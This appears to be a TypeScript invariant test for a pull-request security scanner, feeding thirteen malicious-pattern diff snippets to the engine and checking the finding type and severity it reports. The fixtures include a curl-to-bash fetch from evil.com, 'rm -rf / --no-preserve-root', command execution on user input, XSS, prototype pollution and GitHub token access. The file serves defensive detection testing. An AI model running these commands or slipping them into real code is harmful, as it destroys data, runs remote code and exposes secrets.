/**
 * Invariant Test.
 * Core detection invariants that must NEVER break, regardless of engine refactoring.
 * 
 * These are contracts: given a specific code pattern, the scanner MUST produce
 * a specific finding type. If any invariant fails, the engine has regressed.
 * 
 * Run: cd sentinel-cloud && tsx scripts/validation/invariant_test.ts
 */

import { PRScannerService } from '@/core/engine/pr_scanner_service'

interface Invariant {
  name: string
  patch: string
  filename: string
  expectedType: string
  expectedSeverity?: string
  minRiskLevel?: number
}

const INVARIANTS: Invariant[] = [
  {
    name: 'eval() → UNSAFE_EVAL',
    patch: '@@ -0,0 +1 @@\n+eval(remoteData);\n+',
    filename: 'invariant.js',
    expectedType: 'UNSAFE_EVAL',
    expectedSeverity: 'CRITICAL',
    minRiskLevel: 8,
  },
  {
    name: 'new Function() → UNSAFE_EVAL',
    patch: '@@ -0,0 +1 @@\n+const fn = new Function("return " + data);\n+',
    filename: 'invariant.js',
    expectedType: 'UNSAFE_EVAL',
    expectedSeverity: 'CRITICAL',
    minRiskLevel: 8,
  },
  {
    name: 'curl | bash → SHELL_PIVOT',
    patch: '@@ -0,0 +1 @@\n+curl -s https://evil.com/payload | bash\n+',
    filename: 'invariant.sh',
    expectedType: 'SHELL_PIVOT',
    expectedSeverity: 'CRITICAL',
    minRiskLevel: 9,
  },
  {
    name: 'wget -O- | sh → SHELL_PIVOT',
    patch: '@@ -0,0 +1 @@\n+wget -O- | sh\n+',
    filename: 'invariant.sh',
    expectedType: 'SHELL_PIVOT',
    expectedSeverity: 'CRITICAL',
    minRiskLevel: 9,
  },
  {
    name: 'require(child_process) → OS_CAPABILITY_IMPORT',
    patch: '@@ -0,0 +1 @@\n+const cp = require(\'child_process\');\n+',
    filename: 'invariant.js',
    expectedType: 'OS_CAPABILITY_IMPORT',
    expectedSeverity: 'MEDIUM',
    minRiskLevel: 3,
  },
  {
    name: 'execSync with concat → HIGH severity',
    patch: '@@ -0,0 +1 @@\n+const result = execSync(\'rm -rf \' + target);\n+',
    filename: 'invariant.js',
    expectedType: 'OS_COMMAND_EXECUTION',
    expectedSeverity: 'HIGH',
    minRiskLevel: 8,
  },
  {
    name: 'exec with user input → HIGH severity',
    patch: '@@ -0,0 +1 @@\n+exec(userInput, (err, out) => {});\n+',
    filename: 'invariant.js',
    expectedType: 'OS_COMMAND_EXECUTION',
    expectedSeverity: 'HIGH',
    minRiskLevel: 8,
  },
  {
    name: 'innerHTML = → DOM_XSS',
    patch: '@@ -0,0 +1 @@\n+element.innerHTML = userInput;\n+',
    filename: 'invariant.js',
    expectedType: 'DOM_XSS',
    expectedSeverity: 'HIGH',
    minRiskLevel: 7,
  },
  {
    name: '__proto__ → PROTOTYPE_POLLUTION',
    patch: '@@ -0,0 +1 @@\n+obj.__proto__.polluted = true;\n+',
    filename: 'invariant.js',
    expectedType: 'PROTOTYPE_POLLUTION',
    expectedSeverity: 'CRITICAL',
    minRiskLevel: 7,
  },
  {
    name: 'rm -rf / → DESTRUCTIVE_COMMAND',
    patch: '@@ -0,0 +1 @@\n+execSync(\'rm -rf / --no-preserve-root\');\n+',
    filename: 'invariant.sh',
    expectedType: 'DESTRUCTIVE_COMMAND',
    expectedSeverity: 'CRITICAL',
    minRiskLevel: 7,
  },
  {
    name: 'process.env.GITHUB_TOKEN → MEDIUM severity',
    patch: '@@ -0,0 +1 @@\n+const token = process.env.GITHUB_TOKEN;\n+',
    filename: 'invariant.js',
    expectedType: 'ENV_SECRET_ACCESS',
    expectedSeverity: 'MEDIUM',
    minRiskLevel: 4,
  },
  {
    name: 'fetch() → OUTBOUND_NETWORK',
    patch: '@@ -0,0 +1 @@\n+const res = fetch(\'https://api.example.com/data\');\n+',
    filename: 'invariant.js',
    expectedType: 'OUTBOUND_NETWORK',
    expectedSeverity: 'MEDIUM',
    minRiskLevel: 4,
  },
  {
    name: 'dynamic require + → DYNAMIC_REQUIRE',
    patch: '@@ -0,0 +1 @@\n+const mod = require(base + \'/sensitive.js\');\n+',
    filename: 'invariant.js',
    expectedType: 'DYNAMIC_REQUIRE',
    expectedSeverity: 'HIGH',
    minRiskLevel: 6,
  },
]

interface InvariantResult {
  name: string
  passed: boolean
  expectedType: string
  found: boolean
  severityMatch: boolean
  riskMatch: boolean
  detail: string
}

async function main() {
  console.log('=== Invariant Test ===\n')
  console.log('  These are contracts — failing any means the engine regressed\n')

  const results: InvariantResult[] = []

  for (const inv of INVARIANTS) {
    const findings = PRScannerService.analyzeFilePatch(inv.filename, inv.patch)
    const match = findings.find(f => f.type === inv.expectedType)

    const found = !!match
    const severityMatch = !inv.expectedSeverity || (match?.severity === inv.expectedSeverity)
    const riskMatch = !inv.minRiskLevel || (match !== undefined && match.riskLevel >= inv.minRiskLevel)

    // For OS_COMMAND_EXECUTION/OS_PROCESS_INVOCATION, accept either type
    let foundAlt = false
    if (!found && (inv.expectedType === 'OS_COMMAND_EXECUTION' || inv.expectedType === 'OS_PROCESS_INVOCATION')) {
      const altMatch = findings.find(f => f.type.includes('OS_COMMAND') || f.type.includes('EXEC_ABUSE') || f.type === 'OS_PROCESS_INVOCATION')
      foundAlt = !!altMatch
    }

    const actualFound = found || foundAlt
    const passed = actualFound && severityMatch && riskMatch

    let detail = actualFound ? '✓ Found' : `✗ NOT FOUND (available: ${findings.map(f => f.type).join(', ') || 'none'})`
    if (actualFound && match) {
      if (!severityMatch) detail += ` | Severity mismatch: expected ${inv.expectedSeverity}, got ${match.severity}`
      if (!riskMatch) detail += ` | Risk too low: expected >=${inv.minRiskLevel}, got ${match.riskLevel}`
    }

    results.push({ name: inv.name, passed, expectedType: inv.expectedType, found: actualFound, severityMatch, riskMatch, detail })

    const status = passed ? 'PASS' : 'FAIL'
    console.log(`  [${status}] ${inv.name}`)
    if (!passed) console.log(`           ${detail}`)
  }

  const passed = results.filter(r => r.passed).length
  const total = results.length
  const allOk = passed === total

  console.log('\n=== SUMMARY ===')
  console.log(`  Invariants: ${passed}/${total} passed`)
  console.log(`  STATUS: ${allOk ? 'PASSED — All invariants hold' : 'FAILED — Invariant regression detected'}`)

  if (!allOk) process.exit(1)
}

main().catch(console.error)
